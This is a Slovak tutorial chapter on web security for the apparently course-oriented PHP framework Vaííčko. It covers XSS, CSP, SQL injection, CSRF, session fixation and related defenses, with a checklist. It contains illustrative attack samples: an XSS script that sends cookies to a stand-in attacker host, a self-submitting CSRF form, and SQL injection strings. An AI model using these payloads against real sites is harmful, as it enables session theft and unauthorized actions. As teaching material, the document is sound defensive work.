# Bezpečnosť

Webová aplikácia je dostupná komukoľvek, preto musí počítať s tým, že niektorí používatelia budú posielať úmyselne upravené žiadosti. Framework niektoré
útoky sťažuje, ale za bezpečnosť aplikácie je zodpovedný vývojár. V tejto kapitole sú zhrnuté najdôležitejšie zásady.

Možno si hovoríte, že semestrálnu prácu nikto napádať nebude. Bezpečnosť však nie je doplnok, ktorý sa pridá na konci, ale spôsob, akým sa píše
každý riadok kódu. Väčšina zraniteľností nevzniká zložitými trikmi, ale obyčajnou nepozornosťou: zabudnutým ošetrením výpisu, SQL dopytom
poskladaným z reťazcov alebo chýbajúcou kontrolou vlastníka záznamu. Práve tieto chyby sa každoročne objavujú v rebríčku
[OWASP Top 10](https://owasp.org/www-project-top-ten/) najčastejších rizík webových aplikácií. A návyky, ktoré si osvojíte teraz, si
prenesiete do praxe.

V tejto kapitole sa dozviete:

- ako fungujú najčastejšie útoky na webové aplikácie (XSS, SQL injection, CSRF, _mass assignment_, _session fixation_) a ako sa im brániť,
- čo pre bezpečnosť robí framework Vaííčko a čo musíte zabezpečiť sami,
- ako skontrolovať aplikáciu pred jej odovzdaním (kontrolný zoznam na konci kapitoly).

> __Základné pravidlo:__ Všetko, čo prichádza od používateľa (GET a POST parametre, cookies, nahrané súbory, HTTP hlavičky), môže obsahovať čokoľvek.
> Nikdy tomu slepo neverte.

Prakticky všetky útoky v tejto kapitole majú spoločnú príčinu: __dáta od používateľa sa dostanú do kontextu, kde sa interpretujú ako kód__ –
do HTML stránky (XSS), do SQL príkazu (SQL injection) alebo do súboru, ktorý server spustí (nahrávanie súborov). Obrana je preto vždy podobná:
dáta pred vložením do iného kontextu správne ošetriť, alebo ich odovzdať oddelene od kódu.

## XSS (Cross-Site Scripting)

Ak aplikácia vypíše text od používateľa do HTML stránky bez úpravy, útočník môže do stránky vložiť vlastný JavaScript, ktorý sa spustí v prehliadači
iných používateľov (napr. príspevok s textom `<script>...</script>`).

Ako by taký útok vyzeral? Útočník pridá do diskusie príspevok s textom:

```html
Pekný článok!<script>new Image().src = 'https://utocnik.example/?c=' + document.cookie;</script>
```

Ak pohľad vypíše text príspevku bez úpravy (`<?= $post->getText() ?>`), prehliadač každého návštevníka diskusie skript spustí, akoby bol
súčasťou aplikácie. Skript môže odoslať útočníkovi cookies (vrátane identifikátora session, s ktorým sa útočník prihlási ako obeť), meniť obsah
stránky, alebo v mene prihláseného používateľa odosielať žiadosti. Rozlišujú sa dva hlavné typy XSS:

- __Uložené (_stored_) XSS__ – škodlivý kód sa uloží do databázy (príspevok, komentár, meno v profile) a spustí sa každému, kto si stránku zobrazí.
- __Odrazené (_reflected_) XSS__ – škodlivý kód je súčasťou URL adresy (napr. `?search=<script>...`) a aplikácia ho „odrazí“ späť do stránky,
  napr. vo vete _„Výsledky pre: ...“_. Útočník musí obeť nalákať na kliknutie na pripravený odkaz.

__Ochrana:__ Každý text, ktorý pochádza od používateľa (aj ten, ktorý je uložený v databáze), vypisujte v pohľade cez funkciu `e()`. Funkcia je
dostupná v celej aplikácii a nahradí znaky so špeciálnym významom v HTML (`<`, `>`, `&`, `"`, `'`) ich HTML entitami, takže sa zobrazia ako text
a prehliadač ich nevykoná. Hodnotu `null` vypíše ako prázdny reťazec:

```php
<p><?= e($post->getText()) ?></p>
<input type="text" name="title" value="<?= e($title) ?>">
```

Funkcia `e()` je skratkou pre PHP funkciu `htmlspecialchars()` s bezpečnými nastaveniami (ošetrenie jednoduchých aj dvojitých úvodzoviek,
kódovanie UTF-8). Text útočníka z predchádzajúceho príkladu sa po ošetrení dostane do HTML ako `&lt;script&gt;...`, takže ho prehliadač
zobrazí ako obyčajný text a nespustí. Ošetrenie úvodzoviek je dôležité najmä pri výpise do hodnôt atribútov – bez neho by hodnota
`" onfocus="alert(1)` „vyskočila“ z atribútu `value` a pridala do značky vlastný atribút s JavaScriptom.

> __Zásada:__ Ošetruje sa pri __výpise__, nie pri ukladaní. Do databázy ukladajte text presne tak, ako ho používateľ zadal, a funkciu `e()`
> použite v pohľade. Ten istý text totiž môžete neskôr potrebovať v inom kontexte (JSON, e-mail, export do CSV), kde by HTML entity prekážali.

Funkcia `e()` nestačí v týchto situáciách:

* __URL adresa od používateľa__ (napr. odkaz na web v profile) – hodnota `javascript:alert(1)` je po ošetrení stále platný odkaz, ktorý spustí JavaScript.
  Pred uložením overte, že adresa začína `http://` alebo `https://`.
* __Dáta vložené do JavaScriptu__ – dáta pre JavaScript odovzdávajte cez atribúty `data-` (pozri [JavaScript a AJAX](29-JavaScript-a-AJAX.md)), alebo
  pomocou funkcie `json_encode()` s príznakmi `JSON_HEX_TAG | JSON_HEX_AMP | JSON_HEX_APOS | JSON_HEX_QUOT`.

> __Pozor!__ Funkciu `e()` nepoužívajte na HTML kód, ktorý zámerne vytvorila aplikácia, napr. na premennú `$contentHTML` v rozložení. Zobrazil by sa
> ako text so značkami.

## Content Security Policy

Ako ďalšiu, voliteľnú vrstvu ochrany proti XSS môže framework s HTML stránkami posielať HTTP hlavičku _Content-Security-Policy_ (CSP). Ňou
prehliadaču oznamuje, odkiaľ smie stránka načítať skripty, štýly, obrázky a ďalšie zdroje. Aj keby sa útočníkovi podarilo vložiť do stránky vlastný
skript, prehliadač ho nespustí.

Ochrana je __štandardne vypnutá__: konštanta `CONTENT_SECURITY_POLICY` v súbore `App/Configuration.php` má hodnotu `null` a framework hlavičku
neposiela. Zapnete ju tak, že do konštanty zapíšete pravidlá. Vzorové pravidlá, ktoré nájdete aj v komentári v konfigurácii, povoľujú len vlastné
skripty a štýly a súbory z CDN, z ktorého sa načítava Bootstrap:

```php
public const CONTENT_SECURITY_POLICY = "default-src 'self'; "
    . "script-src 'self' https://cdn.jsdelivr.net; "
    . "style-src 'self' https://cdn.jsdelivr.net; "
    . "img-src 'self' data: https:; "
    . "object-src 'none'; "
    . "base-uri 'self'";
```

Hlavička sa posiela len s odpoveďami, ktoré zobrazujú pohľad (metóda `html()`). Odpovede vo formáte JSON a presmerovania ju neobsahujú.

### Režim „len hlásenie“ a vynútenie pravidiel

Zapnutá CSP môže fungovať v dvoch režimoch, ktoré určuje konštanta `CONTENT_SECURITY_POLICY_REPORT_ONLY`:

| Hodnota | Hlavička | Správanie prehliadača |
|---|---|---|
| `true` (predvolené) | `Content-Security-Policy-Report-Only` | Nič neblokuje, porušenie pravidiel len vypíše do konzoly vo vývojárskych nástrojoch (F12) s označením `[Report Only]`. |
| `false` | `Content-Security-Policy` | Zdroje, ktoré porušujú pravidlá, zablokuje. Stránka je skutočne chránená. |

Odporúčame postupovať takto: aplikáciu od začiatku píšte tak, aby pravidlá neporušovala (JavaScript a štýly len v samostatných súboroch). Potom
CSP zapnite v režime „len hlásenie“, prejdite všetky stránky aplikácie a opravte všetko, čo prehliadač v konzole nahlási ako
`[Report Only] Refused to ...`. Keď už žiadne hlásenia nie sú, nastavte `CONTENT_SECURITY_POLICY_REPORT_ONLY` na `false`:

```php
public const CONTENT_SECURITY_POLICY_REPORT_ONLY = false; // pravidlá sa vynucujú
```

### Čo vzorové pravidlá zakazujú

Vzorové pravidlá majú na vývoj aplikácie tieto dôsledky (v režime „len hlásenie“ sa uvedené situácie len hlásia v konzole, po vynútení
pravidiel prestanú fungovať):

| Čo je zakázané | Riešenie |
|---|---|
| JavaScript priamo v HTML: `<script>...</script>`, atribúty `onclick="..."`, `onsubmit="..."` a pod., odkazy `href="javascript:..."` | JavaScript píšte do súborov v `public/js` a udalosti obsluhujte cez `addEventListener()`. |
| Štýly priamo v HTML: atribút `style="..."` a značka `<style>` | Štýly píšte do súborov v `public/css`, prípadne použite triedy Bootstrapu. |
| Skripty a štýly z iných serverov ako `cdn.jsdelivr.net` | Server doplňte do `script-src`, resp. `style-src`. |
| Obrázky z iných serverov cez nezabezpečený protokol `http://` | Použite adresu `https://` (tie sú povolené), alebo obrázok uložte do `public/images`. |
| Fonty z iných serverov (napr. Google Fonts, ikony Bootstrap Icons z CDN) | Doplňte direktívu `font-src`, napr. `font-src 'self' https://cdn.jsdelivr.net`. |
| Vložené stránky z iných serverov (`<iframe>`, napr. YouTube, mapy) | Doplňte direktívu `frame-src`, napr. `frame-src https://www.youtube.com`. |
| Volania `fetch()` na iné servery | Doplňte direktívu `connect-src`, napr. `connect-src 'self' https://api.example.com`. |

Napríklad pre použitie Google Fonts upravte pravidlá takto:

```php
public const CONTENT_SECURITY_POLICY = "default-src 'self'; "
    . "script-src 'self' https://cdn.jsdelivr.net; "
    . "style-src 'self' https://cdn.jsdelivr.net https://fonts.googleapis.com; "
    . "font-src 'self' https://fonts.gstatic.com; "
    . "img-src 'self' data: https:; "
    . "object-src 'none'; "
    . "base-uri 'self'";
```

> __Tip:__ Porušenie pravidiel nájdete v konzole vo vývojárskych nástrojoch prehliadača (F12) v hlásení „Refused to ... because it violates the
> following Content Security Policy directive: ...“ (v režime „len hlásenie“ s predponou `[Report Only]`). Hlásenie obsahuje aj názov direktívy,
> ktorú treba upraviť.

> __Poznámka:__ Povolenie hodnoty `'unsafe-inline'` v direktíve `script-src` (aby fungoval JavaScript priamo v HTML) má rovnaký účinok, ako keby ste
> ochranu proti XSS vôbec nezapli.

## SQL Injection

Ak hodnotu od používateľa vložíte priamo do textu SQL príkazu, útočník môže zmeniť význam príkazu a napr. získať alebo zmazať dáta.

```php
// ZLE – nikdy takto!
$posts = Post::getAll("`text` LIKE '%" . $request->value('search') . "%'");

// SPRÁVNE – hodnota sa posiela ako parameter
$posts = Post::getAll('`text` LIKE ?', ['%' . $request->value('search') . '%']);
```

Prečo je prvý zápis nebezpečný? Predstavte si, že používateľ do vyhľadávania zadá text `' OR '1'='1`. Spojením reťazcov vznikne podmienka:

```sql
`text` LIKE '%' OR '1'='1%'
```

Apostrof v zadanom texte ukončil reťazec a zvyšok sa stal súčasťou SQL príkazu. Podmienka je teraz pravdivá pre každý riadok. Pri vyhľadávaní to
„len“ zobrazí všetky záznamy, no rovnakým spôsobom sa dá v prihlasovacom formulári obísť kontrola hesla, alebo pomocou `UNION SELECT` čítať
dáta z iných tabuliek (napr. hashe hesiel z tabuľky `users`).

Pri parametrizovanom dopyte (_prepared statement_) sa SQL príkaz s otáznikmi a hodnoty odovzdávajú __oddelene__. Hodnoty sa do príkazu
dostanú vždy len ako dáta, nikdy ako jeho súčasť – buď ich databáza doplní až po analýze príkazu, alebo ich (ako vo Vaííčku, kde má PDO zapnuté
emulované prepared statements) knižnica PDO pred odoslaním správne ošetrí. Apostrof v hodnote je preto len obyčajný znak, ktorý sa
hľadá v texte. Vy sa o žiadne ošetrovanie starať nemusíte – stačí hodnoty nevkladať do SQL príkazu ručne. Framework Vaííčko parametre podporuje vo všetkých metódach modelu, ktoré prijímajú podmienku (`getAll()`, `getCount()`,
`getAllRelated()`) aj v metóde `executeRawSQL()`.

__Ochrana:__ Hodnoty od používateľa posielajte vždy ako parametre (znak `?` v podmienke). Pozor na parameter `orderBy` metódy `getAll()`, ten sa do SQL
príkazu vkladá priamo. Ak má používateľ možnosť zvoliť zoradenie, povoľte len hodnoty zo zoznamu:

```php
$allowed = ['newest' => '`id` desc', 'oldest' => '`id` asc', 'text' => '`text` asc'];
$orderBy = $allowed[$request->value('sort')] ?? $allowed['newest'];
$posts = Post::getAll(orderBy: $orderBy);
```

## Heslá

* Heslá nikdy neukladajte v čitateľnej podobe. Ukladajte len ich _hash_ vytvorený funkciou `password_hash()` a overujte ich funkciou `password_verify()`.
* Nepoužívajte funkcie `md5()` ani `sha1()`, na hashovanie hesiel nie sú vhodné.
* Pri neúspešnom prihlásení neprezrádzajte, či bol zlý login alebo heslo.

Hash je jednosmerný – z uloženého hashu sa pôvodné heslo nedá vypočítať. Funkcia `password_hash()` navyše ku každému heslu pridá náhodnú soľ
a používa zámerne pomalý algoritmus, takže ani pri úniku databázy útočník nemôže rýchlo vyskúšať milióny hesiel. Funkcie `md5()` a `sha1()`
sú naopak navrhnuté tak, aby boli čo najrýchlejšie, a pre bežné heslá existujú hotové tabuľky ich hashov. Princíp je podrobnejšie vysvetlený
a príklad je v článku [Autentifikácia](25-Autentifikácia.md).

## Autorizácia a identifikátory v URL adrese

Ak akcia pracuje so záznamom podľa parametra `id`, používateľ môže v URL adrese zmeniť `id` a pokúsiť sa upraviť alebo zmazať cudzí záznam.

__Ochrana:__ V metóde `authorize()` overte, či má používateľ k danému záznamu prístup (pozri [Autorizácia](26-Autorizácia.md)). Skrytie tlačidiel v pohľade
nestačí.

## Hromadné priradenie atribútov

Metóda `setFromRequest()` nastaví atribúty modelu podľa parametrov žiadosti. Útočník môže do žiadosti pridať aj parametre, ktoré vo formulári nie sú,
napr. `role=admin` alebo `userId=...`, a zmeniť tak atribúty, ktoré meniť nemá (útok _mass assignment_).

__Ochrana:__ Framework preto vyžaduje zoznam povolených atribútov (konštanta `MODEL_REQUIRE_FILLABLE` je štandardne `true`). Zoznam uvediete
v modeli v statickom atribúte `$fillable`, alebo ho pošlete ako druhý parameter metódy `setFromRequest()`. Primárny kľúč metóda nenastaví nikdy.
Podrobnosti sú v článku [Ukladanie modelu do DB](16-Ukladanie-modelu-do-DB.md). Citlivé atribúty (autor, rola, cena a pod.) do zoznamu nikdy
nezaraďujte a nastavujte ich v kontroléri sami.

## Zmena dát metódou GET a CSRF

Akcie, ktoré menia dáta (uloženie, zmazanie a pod.), vykonávajte len metódou _POST_ a kontrolujte to v akcii (`$request->isPost()`). Odkaz
(metóda _GET_) môže otvoriť aj iná stránka, napr. pomocou obrázka `<img src="http://localhost/?c=post&a=delete&id=5">`.

Iná stránka však môže prehliadač prinútiť odoslať aj formulár metódou _POST_. Prehliadač k žiadosti pripojí cookie so _session_ a aplikácia ju vykoná
v mene prihláseného používateľa. Tento útok sa nazýva __CSRF__ (_Cross-Site Request Forgery_).

Priebeh útoku si predstavte takto: používateľ je prihlásený vo vašej aplikácii a v inej záložke otvorí stránku útočníka. Tá obsahuje skrytý
formulár, ktorý JavaScript ihneď odošle na vašu aplikáciu:

```html
<form id="f" method="post" action="http://localhost/?c=post&a=delete">
    <input type="hidden" name="id" value="5">
</form>
<script>document.getElementById('f').submit();</script>
```

```mermaid
sequenceDiagram
    participant P as Prehliadač obete
    participant U as Stránka útočníka
    participant S as Vaša aplikácia
    participant DB as Databáza
    P->>S: prihlásenie, prehliadač dostane cookie PHPSESSID
    P->>U: obeť otvorí stránku útočníka
    U-->>P: HTML so skrytým formulárom
    P->>S: POST ?c=post&a=delete, id=5 (+ cookie PHPSESSID)
    S->>DB: session patrí prihlásenému používateľovi – DELETE príspevku 5
    S-->>P: odpoveď (útočník ju ani nepotrebuje vidieť)
```

Aplikácia nemá ako rozoznať, že žiadosť neodoslal používateľ vedome – prišla z jeho prehliadača aj s jeho cookie. Kontrola metódy _POST_ ani
autorizácia tu nepomôžu, pretože žiadosť je z pohľadu servera úplne legitímna.

> __Poznámka:__ Moderné prehliadače k žiadostiam, ktoré iná stránka odošle metódou _POST_, často nepripoja cookies bez atribútu `SameSite`
> (správajú sa, akoby mali hodnotu `Lax`). To útok sťažuje, ale nespoliehajte sa na to – správanie sa líši medzi prehliadačmi a ich verziami.
> Vlastným cookies nastavte atribút `SameSite` explicitne, metóde `setCookie()` stačí odovzdať pole volieb, napr.
> `$response->setCookie('theme', $theme, ['expires' => time() + 3600, 'httponly' => true, 'samesite' => 'Lax'])`
> (pozri [Session a cookies](22-Session-a-cookies.md)).

Framework proti CSRF útoku ochranu (token) neobsahuje. Ak ju chcete doplniť, každý formulár musí obsahovať náhodný token uložený v _session_, ktorý iná stránka nepozná. Útočník síce dokáže prinútiť prehliadač
odoslať formulár, ale nedokáže si prečítať obsah vašej stránky (zabraňuje tomu pravidlo _Same-Origin Policy_ v prehliadači), a teda ani
token, ktorý je v nej. Žiadosť bez správneho tokenu aplikácia odmietne. Jednoduchá pomocná trieda
`App/Helpers/Csrf.php`:

```php
<?php

namespace App\Helpers;

class Csrf
{
    private const KEY = 'csrf_token';

    public static function token(): string
    {
        // session spúšťa framework pri zapnutej autentifikácii (konštanta AUTH_CLASS)
        if (empty($_SESSION[self::KEY])) {
            $_SESSION[self::KEY] = bin2hex(random_bytes(32));
        }
        return $_SESSION[self::KEY];
    }

    public static function isValid(mixed $token): bool
    {
        return is_string($token) && hash_equals(self::token(), $token);
    }
}
```

Do každého formulára pridajte skryté pole:

```php
<input type="hidden" name="csrf" value="<?= \App\Helpers\Csrf::token() ?>">
```

A v akcii, ktorá formulár spracúva, token skontrolujte:

```php
if (!$request->isPost() || !Csrf::isValid($request->post('csrf'))) {
    throw new HttpException(403);
}
```

## Session

Po prihlásení je vhodné zmeniť identifikátor _session_, aby útočník nemohol použiť identifikátor, ktorý získal ešte pred prihlásením (útok _session
fixation_). Útok funguje tak, že útočník najskôr sám navštívi aplikáciu a získa platný identifikátor session. Ten potom podstrčí obeti (napr.
cez zraniteľnosť na inej subdoméne alebo na zdieľanom počítači). Keď sa obeť prihlási, prihlásenie sa zapíše do session s identifikátorom, ktorý
útočník pozná – a útočník je zrazu prihlásený ako obeť. Ak sa pri prihlásení vygeneruje nový identifikátor, starý stratí platnosť a útok zlyhá.

Framework sa o to stará sám: trieda `SessionAuthenticator` po úspešnom overení mena a hesla zavolá metódu `Session::regenerateId()` (ktorá
použije PHP funkciu `session_regenerate_id(true)`) a až potom uloží identitu do session. Ak svoj autentifikátor odvodíte od triedy
`SessionAuthenticator` (ako `DummyAuthenticator` alebo `DbAuthenticator` z kapitoly [Autentifikácia](25-Autentifikácia.md)), ochranu máte
automaticky. Ak by ste písali úplne vlastnú implementáciu rozhrania `IAuthenticator`, nezabudnite po prihlásení zavolať
`$app->getSession()->regenerateId()` sami.

> __Poznámka:__ Automatické generovanie nového identifikátora po prihlásení je súčasťou frameworku od verzie 3.1.0.

## Nahrávanie súborov

Nahraný súbor môže byť napr. PHP skript, ktorý by sa po otvorení jeho URL adresy na serveri spustil. Typ súboru preto zisťujte z jeho obsahu, ukladajte
ho pod vlastným náhodným názvom a s príponou podľa zisteného typu. Podrobnosti sú v článku [Nahrávanie súborov](21-Nahrávanie-súborov.md).

## Zobrazovanie chýb

Detaily chýb (súbor, riadok, zásobník volaní, SQL dopyty) pomáhajú pri vývoji, ale útočníkovi prezrádzajú informácie o aplikácii. Pred nasadením
(odovzdaním) aplikácie v súbore `App/Configuration.php` nastavte:

```php
public const SHOW_EXCEPTION_DETAILS = false;
public const SHOW_SQL_QUERY = false;
```

## Kontrolný zoznam

- [ ] Všetky výpisy textov od používateľa sú ošetrené funkciou `e()`.
- [ ] Stránka neobsahuje JavaScript ani štýly priamo v HTML. Ak používate CSP, v konzole prehliadača nie sú hlásenia o jej porušení
      a `CONTENT_SECURITY_POLICY_REPORT_ONLY` je `false`.
- [ ] Všetky SQL dopyty používajú parametre, `orderBy` obsahuje len povolené hodnoty.
- [ ] Heslá sú uložené ako hash z `password_hash()`.
- [ ] Každý kontrolér má metódu `authorize()`, ktorá kontroluje aj vlastníka záznamu.
- [ ] Všetky vstupy sú validované na serveri, nie len v HTML formulári.
- [ ] `setFromRequest()` nastavuje len atribúty uvedené v `$fillable`, citlivé atribúty v zozname nie sú.
- [ ] Akcie meniace dáta sú dostupné len metódou _POST_.
- [ ] Nahrané súbory majú overený typ a náhodný názov.
- [ ] `SHOW_EXCEPTION_DETAILS` a `SHOW_SQL_QUERY` sú vypnuté.

## Čo robí framework a čo vy

| Oblasť | Čo zabezpečí Vaííčko | Čo musíte urobiť vy |
|---|---|---|
| XSS | Poskytuje funkciu `e()`, voliteľne posiela hlavičku CSP. | Ošetriť každý výpis v pohľadoch, nepoužívať `innerHTML` s dátami od používateľa. |
| SQL injection | Metódy modelu podporujú parametre `?`. | Hodnoty posielať ako parametre, `orderBy` brať len zo zoznamu povolených hodnôt. |
| Heslá | Vzorový autentifikátor overuje heslo cez `password_verify()`. | Pri registrácii ukladať len `password_hash()`. |
| Autorizácia | Volá `authorize()` pred každou akciou. | Implementovať `authorize()` v každom kontroléri vrátane kontroly vlastníka. |
| Mass assignment | `setFromRequest()` vyžaduje zoznam povolených atribútov. | Do `$fillable` nezaradiť citlivé atribúty. |
| CSRF | Umožní nastaviť cookies s atribútom `SameSite` (`setCookie()` s poľom volieb). | Kontrolovať metódu _POST_, prípadne doplniť CSRF token. |
| Session fixation | Po prihlásení vygeneruje nový identifikátor session (`SessionAuthenticator`). | Pri vlastnej implementácii `IAuthenticator` volať `regenerateId()` po prihlásení. |
| Chybové hlásenia | Detaily sa dajú vypnúť v konfigurácii. | Pred odovzdaním vypnúť `SHOW_EXCEPTION_DETAILS` a `SHOW_SQL_QUERY`. |

## Zhrnutie

- Všetky vstupy od používateľa považujte za potenciálne škodlivé, aj keď prechádzajú cez váš vlastný formulár.
- Väčšina útokov vzniká, keď sa dáta dostanú do kontextu, kde sa vykonajú ako kód. Obranou je ošetrenie pri výpise (`e()`) a oddelenie dát od
  kódu (parametre v SQL dopytoch).
- O prístupe k akciám a záznamom rozhoduje vždy server, nie skryté tlačidlá v pohľade.
- Akcie meniace dáta prijímajte len metódou _POST_ a zvážte ochranu CSRF tokenom.
- Pred odovzdaním prejdite kontrolný zoznam a vypnite zobrazovanie detailov chýb.

## Otázky a úlohy na precvičenie

1. Vo vzorovej aplikácii dočasne vypíšte text príspevku bez funkcie `e()` a uložte príspevok s textom `<b>tučné</b><script>alert('XSS')</script>`.
   Čo sa stane? Potom výpis opravte a porovnajte zdrojový kód stránky (Ctrl+U) pred a po oprave.
2. Vysvetlite, prečo zadanie textu `' OR '1'='1` do vyhľadávania zmení výsledok dopytu poskladaného z reťazcov, ale nezmení výsledok
   parametrizovaného dopytu.
3. Zapnite CSP v režime „len hlásenie“, prejdite všetky stránky svojej aplikácie a opravte všetky hlásenia v konzole. Potom pravidlá vynúťte.
4. Doplňte do svojej aplikácie triedu `Csrf` a použite ju vo všetkých formulároch, ktoré menia dáta. Overte, že formulár s chýbajúcim alebo
   zmeneným tokenom (upravte ho vo vývojárskych nástrojoch) skončí chybou 403.
5. Prejdite kontrolný zoznam na svojej semestrálnej práci a pri každej položke si poznačte, kde v kóde je splnená.
